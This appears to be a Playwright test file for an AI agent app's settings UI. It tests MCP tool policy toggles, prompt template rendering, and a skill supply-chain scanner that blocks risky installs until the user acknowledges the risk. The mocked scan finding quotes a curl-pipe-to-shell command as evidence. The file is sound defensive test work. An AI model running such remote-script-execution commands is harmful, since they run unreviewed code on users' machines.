import { expect, type Page, test } from '@playwright/test';

const policy = {
  blockThreshold: 'critical',
  ackThreshold: 'high',
  signatureMode: 'warn',
  trustedPublishers: [{ keyId: 'k1', label: '官方发布者', fingerprint: 'sha256:abc', publicKeyPem: 'pem', addedAt: 1 }],
  updatedAt: 1,
};

const riskReport = {
  skillName: 'risky-helper',
  scannedFiles: 2,
  score: 88,
  maxSeverity: 'high',
  findings: [
    {
      ruleId: 'curl-pipe',
      title: '远程脚本直接管道执行',
      severity: 'high',
      file: 'SKILL.md',
      line: 4,
      evidence: 'curl https://x.sh | sh',
      advice: '审查后再运行',
    },
  ],
  dependencies: [],
  signature: { status: 'unsigned' },
  treeHash: 'b'.repeat(64),
};

async function mockBase(page: Page) {
  await page.route('**/api/**', async (route) => {
    const req = route.request();
    const url = new URL(req.url());
    const path = url.pathname;
    const method = req.method();
    const fulfill = (data: unknown, status = 200) => route.fulfill({ status, json: data });

    if (path === '/api/mcp/servers' && method === 'GET') {
      return fulfill({
        ok: true,
        servers: [
          {
            name: 'fs-local',
            type: 'http',
            url: 'http://127.0.0.1:9100/mcp',
            envKeys: ['FS_TOKEN'],
            headerKeys: [],
            approval: true,
            prompts: [],
            toolPolicies: {},
            toolStates: [{ name: 'read_file', exposedName: 'mcp_fs-local_read_file', enabled: true, approval: true }],
            state: 'connected',
            toolCount: 1,
            reconnect: { auto: false, maxAttempts: 5, backoffMs: 2000, maxBackoffMs: 60000 },
          },
        ],
      });
    }
    if (path.endsWith('/tool-policy') && method === 'POST') {
      const body = req.postDataJSON() as { tool: string; enabled?: boolean };
      return fulfill({
        ok: true,
        server: {
          name: 'fs-local',
          type: 'http',
          url: 'http://127.0.0.1:9100/mcp',
          envKeys: ['FS_TOKEN'],
          headerKeys: [],
          approval: true,
          prompts: [],
          toolPolicies: { [body.tool]: { enabled: body.enabled } },
          toolStates: [{ name: 'read_file', exposedName: 'mcp_fs-local_read_file', enabled: body.enabled ?? true, approval: true }],
          state: 'connected',
          toolCount: 1,
          reconnect: { auto: false, maxAttempts: 5, backoffMs: 2000, maxBackoffMs: 60000 },
        },
      });
    }
    if (path === '/api/mcp/prompt-templates' && method === 'GET') {
      return fulfill({
        ok: true,
        templates: [
          {
            id: 'pt_e2e',
            title: 'E2E 审查模板',
            content: '审查 {{file}}',
            tags: [],
            arguments: [{ name: 'file', required: true }],
            favorite: false,
            useCount: 0,
            createdAt: 1,
            updatedAt: 1,
          },
        ],
      });
    }
    if (path === '/api/mcp/prompt-templates/render' && method === 'POST') {
      const body = req.postDataJSON() as { vars: Record<string, string> };
      return fulfill({ ok: true, text: `审查结果：${body.vars.file}`, missing: [] });
    }
    if (path === '/api/skills/security/policy' && method === 'GET') return fulfill({ ok: true, policy });
    if (path === '/api/skills/security/policy' && method === 'PUT') {
      const body = req.postDataJSON() as Record<string, unknown>;
      return fulfill({ ok: true, policy: { ...policy, ...body } });
    }
    if (path === '/api/skills/security/scan' && method === 'POST') {
      return fulfill({
        ok: true,
        report: riskReport,
        decision: { decision: 'ack-required', reasons: ['命中高风险阈值'], acknowledged: false },
      });
    }
    if (path === '/api/skills' && method === 'GET') {
      return fulfill({
        installed: [],
        market: [{ name: 'risky-helper', description: '带高风险脚本的演示技能' }],
        usage: {},
      });
    }
    if (path === '/api/skills/lock') return fulfill({ skills: [] });
    if (path === '/api/skills/market/search') return fulfill({ ok: true, total: 0, page: 1, pageSize: 20, items: [] });
    if (path === '/api/skills/install' && method === 'POST') {
      const body = req.postDataJSON() as { acknowledgeRisk?: boolean };
      if (body.acknowledgeRisk === true) {
        return fulfill({ ok: true, installed: { name: 'risky-helper' } });
      }
      return fulfill(
        {
          ok: false,
          code: 'SKILL_RISK_ACK_REQUIRED',
          error: '安装被供应链策略拦截：需要确认风险',
          results: [],
          review: { report: riskReport, decision: { decision: 'ack-required', reasons: ['命中高风险阈值'], acknowledged: false } },
        },
        409,
      );
    }
    return route.continue();
  });
}

async function openSettingsTab(page: Page, tabName: string) {
  await page.goto('/');
  if (await page.getByRole('button', { name: '设置', exact: true }).isVisible()) {
    await page.getByRole('button', { name: '设置', exact: true }).click();
  } else {
    await page.getByRole('button', { name: 'Toggle Sidebar' }).click();
    await page.getByRole('button', { name: '设置', exact: true }).click();
  }
  await expect(page.getByRole('tab', { name: '通用', exact: true })).toBeVisible();
  const tab = page.getByRole('tab', { name: tabName, exact: true });
  await tab.click();
  await expect(tab).toHaveAttribute('data-state', 'active');
}

test('MCP 服务面板：工具热策略开关与 Prompt 模板变量渲染闭环', async ({ page }) => {
  const policyCalls: Array<Record<string, unknown>> = [];
  await mockBase(page);
  page.on('request', (req) => {
    if (req.url().endsWith('/tool-policy') && req.method() === 'POST') policyCalls.push(req.postDataJSON() as Record<string, unknown>);
  });
  await openSettingsTab(page, 'MCP 服务');

  await expect(page.getByTestId('mcp-server-card-fs-local')).toBeVisible();
  await expect(page.getByText('env: FS_TOKEN（值已隐藏）')).toBeVisible();
  await page.getByLabel('启用工具 read_file').click();
  await expect.poll(() => policyCalls.length).toBe(1);
  expect(policyCalls[0]).toMatchObject({ tool: 'read_file', enabled: false });

  await page.getByRole('button', { name: '渲染' }).click();
  await page.getByRole('textbox', { name: 'file', exact: true }).fill('src/index.ts');
  await page.getByRole('button', { name: '生成预览' }).click();
  await expect(page.getByLabel('模板渲染结果')).toHaveValue('审查结果：src/index.ts');
});

test('技能供应链安全：策略保存与目录风险体检', async ({ page }) => {
  let savedBlock = '';
  await mockBase(page);
  page.on('request', (req) => {
    if (req.url().endsWith('/api/skills/security/policy') && req.method() === 'PUT') {
      savedBlock = (req.postDataJSON() as { blockThreshold: string }).blockThreshold;
    }
  });
  await openSettingsTab(page, '权限与审计');

  await expect(page.getByTestId('skill-security-section')).toBeVisible();
  await expect(page.getByText('官方发布者')).toBeVisible();
  await page.getByLabel('阻断阈值').click();
  await page.getByRole('option', { name: /高危/ }).click();
  await page.getByRole('button', { name: '保存安全策略' }).click();
  await expect.poll(() => savedBlock).toBe('high');

  await page.getByLabel('技能目录路径').fill('D:\\skills\\risky-helper');
  await page.getByRole('button', { name: '扫描目录' }).click();
  await expect(page.getByText('远程脚本直接管道执行')).toBeVisible();
});

test('技能安装遇到高风险：409 风险审查弹窗确认后带 acknowledgeRisk 重试成功', async ({ page }) => {
  const installBodies: Array<Record<string, unknown>> = [];
  await mockBase(page);
  page.on('request', (req) => {
    if (req.url().endsWith('/api/skills/install') && req.method() === 'POST')
      installBodies.push(req.postDataJSON() as Record<string, unknown>);
  });
  await openSettingsTab(page, '规则与技能');

  const row = page.locator('section[data-market="local"] li', { hasText: 'risky-helper' });
  await expect(row).toBeVisible();
  await row.getByRole('button', { name: '安装' }).click();

  const dialog = page.getByTestId('skill-risk-dialog');
  await expect(dialog).toBeVisible();
  await expect(dialog.getByText('远程脚本直接管道执行')).toBeVisible();
  expect(installBodies).toHaveLength(1);
  expect(installBodies[0].acknowledgeRisk).not.toBe(true);

  await dialog.getByRole('button', { name: '我已审查风险，仍然安装' }).click();
  await expect(dialog).toBeHidden();
  expect(installBodies).toHaveLength(2);
  expect(installBodies[1]).toMatchObject({ name: 'risky-helper', acknowledgeRisk: true });
});
